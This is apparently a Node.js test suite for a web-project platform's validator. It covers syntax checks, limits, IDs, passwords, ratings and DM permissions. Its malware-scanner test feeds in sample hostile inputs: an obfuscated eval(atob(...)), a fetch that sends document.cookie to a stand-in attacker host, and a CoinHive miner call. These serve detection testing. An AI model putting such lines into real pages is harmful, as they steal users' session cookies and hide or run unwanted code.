import test from 'node:test';
import assert from 'node:assert/strict';
import {
  validateSubmission,
  scanForMalware,
  minifyCodeBundle,
  generateRandomId,
  slugifyProjectName,
  formatCustomProjectPath,
  isTrustedEligible,
  canUserRateCreation,
  canOpenDmWithoutApproval,
  validatePasswordStrength,
  isDefaultStarterTemplate,
  DEFAULT_STARTER_HTML,
  MAX_TOTAL_LINES,
} from './codeValidator';

test('validateSubmission passes clean single-file and split HTML/CSS/JS', () => {
  const res = validateSubmission(
    '<div class="box"><h1>Hello</h1></div>',
    '.box { color: #fff; }',
    'const x = 42; console.log(x);'
  );
  assert.equal(res.valid, true);
  assert.equal(res.errors.length, 0);
});

test('validateSubmission catches HTML unclosed tags with line numbers', () => {
  const res = validateSubmission('<div>\n  <span>Oops\n</div>');
  assert.equal(res.valid, false);
  assert.ok(res.errors.some((e) => e.language === 'html' && e.message.includes('span')));
});

test('validateSubmission catches CSS unclosed braces', () => {
  const res = validateSubmission('<p>Hi</p>', '.card {\n  color: red;\n', '');
  assert.equal(res.valid, false);
  assert.ok(res.errors.some((e) => e.language === 'css'));
});

test('validateSubmission catches JavaScript syntax errors in JS tab and inline scripts', () => {
  const res1 = validateSubmission('<p>Hi</p>', '', 'const broken = ;');
  assert.equal(res1.valid, false);
  assert.ok(res1.errors.some((e) => e.language === 'javascript'));

  const res2 = validateSubmission('<div>ok</div>\n<script>\nlet a = (;\n</script>');
  assert.equal(res2.valid, false);
  assert.ok(res2.errors.some((e) => e.language === 'javascript' && e.line >= 3));
});

test('validateSubmission enforces 30,000 total line limit', () => {
  const hugeHtml = '<div>x</div>\n'.repeat(MAX_TOTAL_LINES + 5);
  const res = validateSubmission(hugeHtml);
  assert.equal(res.valid, false);
  assert.ok(res.errors.some((e) => e.language === 'limits'));
});

test('scanForMalware detects obfuscated eval, cookie exfiltration, and miners', () => {
  const clean = scanForMalware('<h1>Safe App</h1>', 'body{color:white}', 'console.log("hi")');
  assert.equal(clean.flagged, false);

  const obfuscated = scanForMalware('<div></div>', '', 'eval(atob("YWxlcnQoMSk="))');
  assert.equal(obfuscated.flagged, true);

  const exfil = scanForMalware('<div></div>', '', 'fetch("https://evil.test?c=" + document.cookie)');
  assert.equal(exfil.flagged, true);

  const miner = scanForMalware('<script>new CoinHive.Anonymous("abc")</script>');
  assert.equal(miner.flagged, true);
});

test('minifyCodeBundle reduces whitespace and comments', () => {
  const stats = minifyCodeBundle(
    '<!-- comment -->\n<div>\n   <span>Hi</span>\n</div>',
    '/* css */ body {  color:  red;  }',
    '// line comment\nconst a = 1;\n\nconst b = 2;'
  );
  assert.ok(stats.minifiedBytes < stats.originalBytes);
  assert.ok(stats.savedBytes > 0);
});

test('randomized IDs never start from 1 and custom paths format properly', () => {
  for (let i = 0; i < 20; i++) {
    const id = Number(generateRandomId());
    assert.ok(id >= 100_000);
  }
  const slug = slugifyProjectName('Mountain Project!');
  assert.equal(slug, 'mountainproject');
  assert.equal(formatCustomProjectPath(slug, 'AlexDev', '482910'), '/mountainproject-alexdev&482910');
});

test('isTrustedEligible requires email verification and 5 positive creations', () => {
  assert.equal(isTrustedEligible(false, 10), false);
  assert.equal(isTrustedEligible(true, 4), false);
  assert.equal(isTrustedEligible(true, 5), true);
});

test('validatePasswordStrength enforces 8 chars, uppercase, number, and special character', () => {
  assert.equal(validatePasswordStrength('short1!A').valid, true);
  assert.equal(validatePasswordStrength('short1!').valid, false);
  assert.equal(validatePasswordStrength('lowercase1!').valid, false);
  assert.equal(validatePasswordStrength('NoNumber!').valid, false);
  assert.equal(validatePasswordStrength('NoSpecial1').valid, false);
});

test('isDefaultStarterTemplate blocks untouched starter template', () => {
  assert.equal(isDefaultStarterTemplate(DEFAULT_STARTER_HTML, '', ''), true);
  assert.equal(isDefaultStarterTemplate('<h1>Custom App</h1>', '', ''), false);
});

test('canUserRateCreation blocks publishers and collaborators from rating their own projects', () => {
  assert.equal(canUserRateCreation(null, '100', []), false);
  assert.equal(canUserRateCreation('100', '100', []), false);
  assert.equal(canUserRateCreation('200', '100', ['200', '300']), false);
  assert.equal(canUserRateCreation('400', '100', ['200', '300']), true);
});

test('canOpenDmWithoutApproval identifies open DM policy cleanly', () => {
  assert.equal(canOpenDmWithoutApproval('open'), true);
  assert.equal(canOpenDmWithoutApproval('everyone'), false);
  assert.equal(canOpenDmWithoutApproval('followers'), false);
  assert.equal(canOpenDmWithoutApproval('friends'), false);
  assert.equal(canOpenDmWithoutApproval('disabled'), false);
});
